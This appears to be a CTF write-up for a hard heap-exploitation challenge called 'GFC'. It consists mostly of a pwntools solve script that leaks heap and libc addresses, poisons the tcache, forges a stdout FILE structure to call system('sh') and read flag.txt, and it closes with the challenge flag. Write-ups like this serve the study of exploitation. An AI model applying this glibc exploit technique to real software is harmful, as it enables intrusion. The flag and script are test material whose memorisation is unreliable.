# GFC

| | |
|---|---|
| **Category** | Pwn |
| **Difficulty** | Hard |
| **Author** | Water (shuizhuimiaoman) |
| **Phase** | Wave 2 |

**Challenge Description:**

> It's wing lickin' good.

---

## Solve script

```python
from pwn import *
from pathlib import Path

solution_dir = Path(__file__).resolve().parent
elf = context.binary = ELF(str(solution_dir / 'main_patched'))
libc = ELF(str(solution_dir / 'libc.so.6'), checksec=False)
ld = ELF(str(solution_dir / 'ld-linux-x86-64.so.2'), checksec=False)

# context.log_level = 'debug'
context.terminal = 'kitty'

# p = process()
p = remote(args.HOST or 'localhost', int(args.PORT or 1337))

# gdb.attach(p)

sl = lambda d: p.sendline(d)
sla = lambda r, d: p.sendlineafter(r, d)
sa = lambda r, d: p.sendafter(r,d)
s = lambda d: p.send(d)
r = lambda d: p.recv(d)
ru = lambda d: p.recvuntil(d)
rl = lambda: p.recvline()
ua = lambda d: u64(d.ljust(8, b'\x00'))

opt = lambda o: sla(b'> ',str(o).encode())
arg = lambda a: sla(b': ',str(a).encode()) if type(a) == int else sa(b': ',a)

def malloc(sz,dat):
    opt(1)
    arg(sz)
    arg(dat)


def write(idx,dat):
    opt(2)
    arg(idx)
    arg(dat)

def free(idx):
    opt(3)
    arg(idx)
    return ru(b'.\n')[13:-2]

# heap leak
for i in range(8):
    malloc(0x50,b'A')
malloc(0x38,b'A')

free(1)
free(0)
malloc(0x50,b'A')
dat = ua(free(9))
heap = 0

for i in range(3):
    heap += (((heap >> ((4-i)*12)) ^ (dat >> (3-i)*12)) % (1 << 12)) << ((3-i)*12)
print('heap',hex(heap))

# overlapping chunks
for i in range(2,8):
    free(i)

write(8,2*p64(heap+0x590)+b'A'*0x20+p64(0x40))
opt('1'*0x400)

write(8,b'A'*0x30+p64(0xa0))

malloc(0x30,b'A')
malloc(0x10,b'A')

libc.address = ua(free(8))-0x204b20
print('libc',hex(libc.address))

malloc(0x30,p64(libc.address+0x204b20)*2)
malloc(0x30,b'A')
free(10)
free(13)
write(12,p64((heap >> 12)^(libc.sym._IO_2_1_stdin_+0x30)))

malloc(0x30,b'A')
malloc(0x30,p64(libc.sym._IO_2_1_stdin_+0x83)+p64(libc.sym._IO_2_1_stdout_)+p64(libc.sym._IO_2_1_stdout_+0x100))

fs_addr = libc.sym._IO_2_1_stdout_

fs = FileStructure()
fs.flags = u64(b"  " + b"sh".ljust(6, b"\x00"))
fs._IO_write_base = 0
fs._IO_write_ptr = 1
fs._lock = fs_addr+0x10 # Should be null
fs.chain = libc.sym.system
fs._codecvt = fs_addr
fs._wide_data = fs_addr - 0x48
fs.vtable = libc.sym._IO_wfile_jumps

sla(b'> ',bytes(fs))
if args.VERIFY:
    p.sendline(b'cat flag.txt')
    print(p.recvall(timeout=3).decode(errors='replace'))
else:
    p.interactive()
```

## Flag

```text
GCTF26{this_pwn_guy_is_pretty_rich,_how_does_he_have_so_many_houses}
```
